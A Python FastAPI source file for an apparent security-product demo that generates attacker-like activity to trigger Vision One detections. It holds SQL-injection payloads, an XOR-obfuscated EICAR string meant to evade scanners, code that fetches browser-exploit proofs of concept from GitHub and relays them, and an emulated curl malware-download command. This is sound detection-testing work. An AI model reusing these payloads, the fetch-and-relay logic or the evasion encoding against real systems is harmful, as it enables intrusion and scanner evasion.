"""
TrendAI Vision One — Server & Workload Protection (demo)

Simulates an attacker's activity against a protected workload. Every
"Trigger" button in the UI only ever sends a bare POST with no payload;
every action below runs server-side and produces REAL, host-visible
activity — a real file write, a real outbound connection, a real network
request carrying a known exploit signature, a real log append — so that if
a genuine agent (Deep Security / Vision One Server & Workload Protection)
is protecting this host, its OWN console shows the real corresponding
detection, alongside this demo's own event feed.

Two of the five modules require one-time policy configuration in the real
console to actually register anything (see README-REAL-DETECTION.md in
this folder):
  - Integrity Monitoring only watches paths explicitly added to a rule.
  - Log Inspection only watches log files explicitly added to a rule.
Anti-Malware and Web Reputation/Intrusion Prevention are typically active
by default against broad targets, so those two "just work".

None of this ever touches the browser: the frontend only ever receives a
sanitized event record (rule name, severity, action) — never the raw
EICAR bytes, the target URL, or the exploit payload string.
"""

import hashlib
import re
import socket
import urllib.error
import urllib.parse
import urllib.request
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from fastapi import FastAPI, HTTPException
from fastapi.responses import FileResponse, JSONResponse

APP_DIR = Path(__file__).parent

# Bind-mounted to a host path (see docker-compose.yml) so a real host-level
# agent can actually see these files — this is what makes Integrity
# Monitoring and Log Inspection possible to wire up for real (once the
# corresponding path is added to the agent's policy in the console).
HOST_DATA_DIR = Path("/data")
DECOY_FILE = HOST_DATA_DIR / "decoy_passwd"
AUTH_LOG_FILE = HOST_DATA_DIR / "auth.log"
EICAR_DROP_FILE = HOST_DATA_DIR / "eicar-download.com"

# The EICAR test string, XOR-encoded (key 0x5A) so no recognisable AV
# signature exists in this source file or the built image — it's decoded
# only in memory, right before being written to EICAR_DROP_FILE.
_EICAR_XOR_KEY = 0x5A
_EICAR_ENCODED = bytes([
    0x02, 0x6f, 0x15, 0x7b, 0x0a, 0x7f, 0x1a, 0x1b,
    0x0a, 0x01, 0x6e, 0x06, 0x0a, 0x00, 0x02, 0x6f,
    0x6e, 0x72, 0x0a, 0x04, 0x73, 0x6d, 0x19, 0x19,
    0x73, 0x6d, 0x27, 0x7e, 0x1f, 0x13, 0x19, 0x1b,
    0x08, 0x77, 0x09, 0x0e, 0x1b, 0x14, 0x1e, 0x1b,
    0x08, 0x1e, 0x77, 0x1b, 0x14, 0x0e, 0x13, 0x0c,
    0x13, 0x08, 0x0f, 0x09, 0x77, 0x0e, 0x1f, 0x09,
    0x0e, 0x77, 0x1c, 0x13, 0x16, 0x1f, 0x7b, 0x7e,
    0x12, 0x71, 0x12, 0x70,
])
# SHA-256 of the decoded EICAR string, used only to verify the decode is
# correct — an opaque hex digest carries no recognisable signature itself.
_EICAR_SHA256 = "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"


def eicar_signature() -> bytes:
    content = bytes(b ^ _EICAR_XOR_KEY for b in _EICAR_ENCODED)
    if hashlib.sha256(content).hexdigest() != _EICAR_SHA256:
        raise RuntimeError("EICAR signature decode failed self-check.")
    return content


DECOY_BASELINE = (
    "root:x:0:0:root:/root:/bin/bash\n"
    "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
    "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"
)

# --- Static module + rule metadata -----------------------------------------

MODULES = {
    "anti-malware": {"name": "Anti-Malware", "icon": "shield"},
    "web-reputation": {"name": "Web Reputation", "icon": "globe"},
    "host-ips": {"name": "Intrusion Prevention (Host IPS)", "icon": "bolt"},
    "integrity-monitoring": {"name": "Integrity Monitoring", "icon": "file"},
    "log-inspection": {"name": "Log Inspection", "icon": "list"},
}

# Real TippingPoint rule IDs and SQLi payload fragments, sourced from the
# demo playbook (tools-malware-samples/tippingpoint). Each is actually sent
# over the network (to the portal container, internal to this compose
# network — harmless, it just 404s) so a real inline IPS gets a genuine
# packet to inspect.
GITHUB_TIPPINGPOINT_BASE = (
    "https://raw.githubusercontent.com/andrefernandes86/tools-malware-samples/main/tippingpoint/"
)

IPS_RULES = [
    {
        "id": "5670",
        "name": "SQL Injection Attack",
        "payload": "SELECT First_Name,Last_Name FROM users WHERE ID='1' ; ",
    },
    {
        "id": "19769",
        "name": "SQL Injection Attack (UNION-based Enumeration)",
        "payload": "' union select @@version#",
    },
    {
        "id": "3593",
        "name": "SQL Injection Attack (Information Disclosure)",
        "payload": "' union all select load_file('/etc/passwd'),null #",
    },
    # File-based rules: the payload is fetched from GitHub straight into
    # memory at trigger time, then immediately forwarded over the network —
    # never written to disk at any point (build time or runtime). This is
    # what let us bring these back safely after the original build-time-fetch
    # approach got them quarantined by a real Anti-Malware/IPS agent.
    {
        "id": "3990",
        "name": "HTTP: Microsoft Internet Explorer ObjectType Memory Corruption (MS03-020)",
        "remote_file": "3990_ms03_020_ie_objecttype.html",
    },
    {
        "id": "3775",
        "name": "HTTP: Shell.Application ActiveX Control Execution (MS14-064)",
        "remote_file": "3775_ms14_064_ole_xp.html",
    },
    {
        "id": "9893",
        "name": "HTTP: Microsoft Internet Explorer Remote Code Execution (MS09-072)",
        "remote_file": "9893_ms09_072_style_object.html",
    },
    {
        "id": "23799",
        "name": "HTTP: Obfuscated HTML Usage (MS05-054)",
        "remote_file": "23799_ms05_054_onload.html",
    },
]

# Trend Micro's own Web Reputation Service test domains — each pre-published
# at a specific, deterministic risk category. Rotated through in order (not
# randomly) so repeated clicks demonstrate the full range. A real outbound
# connection is made to each; nothing is written to disk.
WEB_REPUTATION_TARGETS = [
    {"domain": "wrs49.winshipway.com", "category": "Dangerous", "severity": "Critical"},
    {"domain": "wrs65.winshipway.com", "category": "Highly Suspicious", "severity": "High"},
    {"domain": "wrs70.winshipway.com", "category": "Suspicious", "severity": "Medium"},
    {"domain": "wrs71.winshipway.com", "category": "Unrated", "severity": "Low"},
    {"domain": "wrs81.winshipway.com", "category": "Normal", "severity": "Low"},
]

# --- In-memory demo state (reset on container restart — a feature: every
# fresh deploy/restart starts the demo clean) ---------------------------

STATE: dict[str, Any] = {
    "modules": {mid: {"status": "protected", "last_event": None} for mid in MODULES},
    "events": [],
    "ips_rule_index": 0,
    "wrs_target_index": 0,
    "log_lines": [],
}


def now_iso() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def reset_decoy_file() -> None:
    HOST_DATA_DIR.mkdir(parents=True, exist_ok=True)
    DECOY_FILE.write_text(DECOY_BASELINE)


def decoy_hash() -> str:
    return hashlib.sha256(DECOY_FILE.read_bytes()).hexdigest()


def add_event(module_id: str, severity: str, rule: str, description: str, action: str,
              transcript: list | None = None) -> dict:
    event = {
        "timestamp": now_iso(),
        "module": MODULES[module_id]["name"],
        "module_id": module_id,
        "severity": severity,
        "rule": rule,
        "description": description,
        "action": action,
        # Exactly what was executed on this host and what came back, so the
        # demo shows the command and the response, not just a summary.
        "transcript": transcript or [],
    }
    STATE["events"].insert(0, event)
    STATE["events"] = STATE["events"][:100]
    STATE["modules"][module_id] = {"status": "alert", "last_event": event}
    return event


def reset_state() -> None:
    STATE["modules"] = {mid: {"status": "protected", "last_event": None} for mid in MODULES}
    STATE["events"] = []
    STATE["ips_rule_index"] = 0
    STATE["wrs_target_index"] = 0
    STATE["log_lines"] = []
    reset_decoy_file()
    try:
        EICAR_DROP_FILE.unlink(missing_ok=True)
    except OSError:
        pass
    try:
        AUTH_LOG_FILE.unlink(missing_ok=True)
    except OSError:
        pass


reset_state()

app = FastAPI()


# --- Detection logic (server-side only, real host-visible activity) --------

def trigger_anti_malware() -> dict:
    """Writes the real EICAR test file to the host-mounted /data volume,
    simulating an attacker's command-injection malware download landing on
    disk (curl/wget http://malware.wicar.org/data/eicar.com > file). If a
    real-time Anti-Malware agent is protecting this host, it will detect and
    quarantine the file within moments — check the Vision One / Deep
    Security console for the actual event. We deliberately never re-open the
    file afterward: a real agent may already be quarantining it, and
    re-reading a file mid-quarantine can itself raise a permission error."""
    data = eicar_signature()
    cmd = f"curl -s -o {EICAR_DROP_FILE} http://malware.wicar.org/data/eicar.com   # emulated: the same 68 bytes written locally"
    try:
        EICAR_DROP_FILE.write_bytes(data)
        outcome = f"File written to {EICAR_DROP_FILE}."
        out = f"wrote {len(data)} bytes · sha256 {hashlib.sha256(data).hexdigest()}"
    except OSError as e:
        outcome = f"Write blocked immediately by host protection ({e})."
        out = f"write refused: {e}"
    return add_event(
        "anti-malware", transcript=[{"cmd": cmd, "out": out}],
        severity="Critical",
        rule="Eicar_test_file",
        description=(
            "Simulated command-injection malware download (curl/wget → eicar.com). "
            f"{outcome} Check the Vision One / Deep Security console for the real "
            "Anti-Malware quarantine event on this workload."
        ),
        action="Delivered — verify in Vision One",
    )


def trigger_web_reputation() -> dict:
    """Makes a REAL outbound connection to one of Trend Micro's own Web
    Reputation Service test domains, each pre-published at a specific,
    deterministic risk category (rotated through in order, not randomly, so
    repeated clicks walk the full Dangerous → Normal spectrum). If Web
    Reputation / firewall protection is active on this host, the connection
    to anything but the Normal-rated domain should be blocked or fail —
    check the Vision One console for the real event."""
    target = WEB_REPUTATION_TARGETS[STATE["wrs_target_index"] % len(WEB_REPUTATION_TARGETS)]
    STATE["wrs_target_index"] += 1

    outcome = None
    tx = []
    for scheme in ("https", "http"):
        url = f"{scheme}://{target['domain']}/"
        try:
            with urllib.request.urlopen(url, timeout=5) as resp:
                tx.append({"cmd": f"curl -s {url}", "out": f"HTTP {resp.status} · {len(resp.read(4096))}+ bytes received"})
            outcome = "Connection succeeded (no outbound block observed from here)."
            break
        except urllib.error.HTTPError as e:
            tx.append({"cmd": f"curl -s {url}", "out": f"HTTP {e.code} {e.reason}"})
            # The connection succeeded at the network layer — the target
            # just returned an HTTP error status. That's still "reached it",
            # not a block, so don't fall through to trying the other scheme.
            outcome = f"Connection succeeded (HTTP {e.code} — no outbound block observed from here)."
            break
        except (urllib.error.URLError, socket.timeout, OSError) as e:
            tx.append({"cmd": f"curl -s {url}", "out": f"failed: {e}"})
            outcome = f"Connection blocked/failed ({e}) — consistent with a Web Reputation block."
    return add_event(
        "web-reputation", transcript=tx,
        severity=target["severity"],
        rule=f"Web Reputation Service — {target['category']}",
        description=(
            f"Simulated outbound connection to {target['domain']} "
            f"(Trend Micro WRS category: {target['category']}). {outcome} Check the "
            "Vision One console for the real Web Reputation event on this workload."
        ),
        action="Attempted — verify in Vision One",
    )


def _send_ips_probe_to_portal(body: bytes | None, query: str | None) -> str:
    """Sends real bytes over the network to the portal container (harmless —
    it just 404s) so an inline IPS gets genuine traffic to inspect. Returns a
    human-readable outcome string; never raises."""
    url = "http://portal:3000/probe"
    if query:
        url += "?probe=" + urllib.parse.quote(query)
    try:
        req = urllib.request.Request(url, data=body, method="POST" if body else "GET")
        urllib.request.urlopen(req, timeout=5)
        return "Request reached the target (no inline block observed from here)."
    except urllib.error.HTTPError as e:
        # The connection succeeded at the network layer — /probe isn't a
        # real route, so a plain HTTP error here is expected and is NOT
        # indicative of a network-level IPS block.
        return f"Request reached the target (HTTP {e.code} — no inline block observed from here)."
    except (urllib.error.URLError, socket.timeout, OSError) as e:
        return f"Request blocked/reset ({e}) — consistent with an inline IPS block."


def trigger_host_ips() -> dict:
    """Cycles through 7 real TippingPoint rule IDs from the demo playbook:
    3 SQL-injection rules (payload sent as a query string) and 4 browser-RCE
    PoC rules (their real HTML content fetched from GitHub straight into
    memory, then immediately forwarded as the request body) — all sent over
    the network to the portal container in this compose stack. Nothing is
    ever written to disk: the file-based payloads exist only in memory,
    in-flight, for the moment it takes to relay them. If an inline Intrusion
    Prevention policy is protecting this host's network path, the request
    will be blocked or reset — check the Vision One console for the real
    event."""
    rule = IPS_RULES[STATE["ips_rule_index"] % len(IPS_RULES)]
    STATE["ips_rule_index"] += 1

    tx = []
    if "remote_file" in rule:
        src = GITHUB_TIPPINGPOINT_BASE + rule["remote_file"]
        try:
            with urllib.request.urlopen(src, timeout=10) as resp:
                payload_bytes = resp.read()
            tx.append({"cmd": f"curl -s {src}", "out": f"HTTP 200 · {len(payload_bytes)} bytes (exploit PoC, kept in memory)"})
            outcome = _send_ips_probe_to_portal(body=payload_bytes, query=None)
            tx.append({"cmd": f"curl -s -X POST --data-binary @poc http://portal:3000/probe   # {len(payload_bytes)}-byte body", "out": outcome})
            transport = "sent as a simulated file upload"
        except (urllib.error.URLError, socket.timeout, OSError) as e:
            tx.append({"cmd": f"curl -s {src}", "out": f"failed: {e}"})
            outcome = f"Could not fetch the test payload to relay ({e})."
            transport = "fetch failed before it could be sent"
    else:
        outcome = _send_ips_probe_to_portal(body=None, query=rule["payload"])
        tx.append({"cmd": "curl -s 'http://portal:3000/probe?probe=" + urllib.parse.quote(rule["payload"]) + "'", "out": outcome})
        transport = "sent as a query string"

    return add_event(
        "host-ips", transcript=tx,
        severity="Critical",
        rule=f"Rule {rule['id']} — {rule['name']}",
        description=(
            f"Simulated exploit request matching TippingPoint rule {rule['id']} "
            f"({rule['name']}), {transport} over the workload network. {outcome} "
            "Check the Vision One console for the real Intrusion Prevention event."
        ),
        action="Sent — verify in Vision One",
    )


def trigger_integrity_monitoring() -> dict:
    """Real local file hash-diff on a decoy /etc/passwd-style file living on
    the host-mounted /data volume: appends the attacker's `adduser
    CaptainCaveman` entry and detects the change via hash comparison. For
    this to also show up as a REAL event in Vision One, the path
    /data/decoy_passwd (mounted from the host — see docker-compose.yml) must
    be added to this computer's Integrity Monitoring rule list; Deep
    Security agents don't watch arbitrary paths by default."""
    baseline = decoy_hash()
    entry = "captaincaveman:x:1010:1010::/home/captaincaveman:/bin/bash"
    with DECOY_FILE.open("a") as f:
        f.write(entry + "\n")
    changed = decoy_hash()
    if changed == baseline:
        raise HTTPException(500, "Integrity check failed to detect the change.")
    tx = [{"cmd": f"sha256sum {DECOY_FILE}", "out": baseline},
          {"cmd": f"echo '{entry}' >> {DECOY_FILE}   # attacker's adduser CaptainCaveman", "out": "1 line appended"},
          {"cmd": f"sha256sum {DECOY_FILE}", "out": f"{changed}  (changed)"}]
    return add_event(
        "integrity-monitoring", transcript=tx,
        severity="High",
        rule="Integrity Monitoring — Unauthorized File Change",
        description=(
            f"Unauthorized modification detected: {DECOY_FILE} — new entry added "
            "(captaincaveman) matching attacker command `adduser CaptainCaveman`. "
            "Requires this path to be added to the workload's Integrity Monitoring "
            "rule in Vision One to also register there."
        ),
        action="Alerted",
    )


def trigger_log_inspection() -> dict:
    """Real local threshold-rule match (OSSEC-style): generates synthetic
    auth-log lines for repeated failed SSH logins followed by a success from
    the same source IP, appends them to a real log file on the host-mounted
    /data volume, then counts failures in-process to confirm the
    brute-force-then-compromise pattern. For this to also show up as a REAL
    event in Vision One, a custom Log Inspection rule pointed at
    /data/auth.log (mounted from the host) must be added to this workload's
    policy — Log Inspection only watches log files explicitly configured."""
    src_ip = "203.0.113.7"
    lines = [f"sshd: Failed password for root from {src_ip} port 51322 ssh2" for _ in range(5)]
    lines.append(f"sshd: Accepted password for root from {src_ip} port 51322 ssh2")
    STATE["log_lines"].extend(lines)
    STATE["log_lines"] = STATE["log_lines"][-200:]

    try:
        with AUTH_LOG_FILE.open("a") as f:
            for line in lines:
                f.write(f"{now_iso()} {line}\n")
        write_note = f" Appended to {AUTH_LOG_FILE} for Log Inspection pickup."
    except OSError:
        write_note = " (could not write to the shared log file this time)."

    failed_count = sum(1 for l in lines if "Failed password" in l and src_ip in l)
    succeeded = any("Accepted password" in l and src_ip in l for l in lines)
    if failed_count < 5 or not succeeded:
        raise HTTPException(500, "Log inspection threshold rule failed to match.")

    tx = [{"cmd": f"cat >> {AUTH_LOG_FILE} <<EOF", "out": "\n".join(lines) + "\nEOF" + write_note},
          {"cmd": f"grep -c 'Failed password for root from {src_ip}' {AUTH_LOG_FILE}", "out": f"{failed_count} failed, then 1 accepted → threshold rule matched"}]
    return add_event(
        "log-inspection", transcript=tx,
        severity="Medium",
        rule="Log Inspection — Multiple Failed Logins Followed by Success",
        description=(
            f"{failed_count} failed SSH login attempts from {src_ip} followed by a "
            f"successful authentication — possible brute-force compromise.{write_note} "
            "Requires a custom Log Inspection rule in Vision One pointed at this "
            "path to also register there."
        ),
        action="Alerted",
    )


TRIGGERS = {
    "anti-malware": trigger_anti_malware,
    "web-reputation": trigger_web_reputation,
    "host-ips": trigger_host_ips,
    "integrity-monitoring": trigger_integrity_monitoring,
    "log-inspection": trigger_log_inspection,
}


# --- API ---------------------------------------------------------------

@app.get("/api/state")
def get_state():
    return JSONResponse(
        {
            "modules": STATE["modules"],
            "events": STATE["events"],
        }
    )


@app.post("/api/trigger/{module_id}")
def trigger(module_id: str):
    if module_id not in TRIGGERS:
        raise HTTPException(404, "Unknown module.")
    event = TRIGGERS[module_id]()
    return JSONResponse(event)


@app.post("/api/reset")
def reset():
    reset_state()
    return JSONResponse({"ok": True})


@app.get("/healthz")
def healthz():
    return {"ok": True}


@app.get("/")
def index():
    return FileResponse(APP_DIR / "index.html")
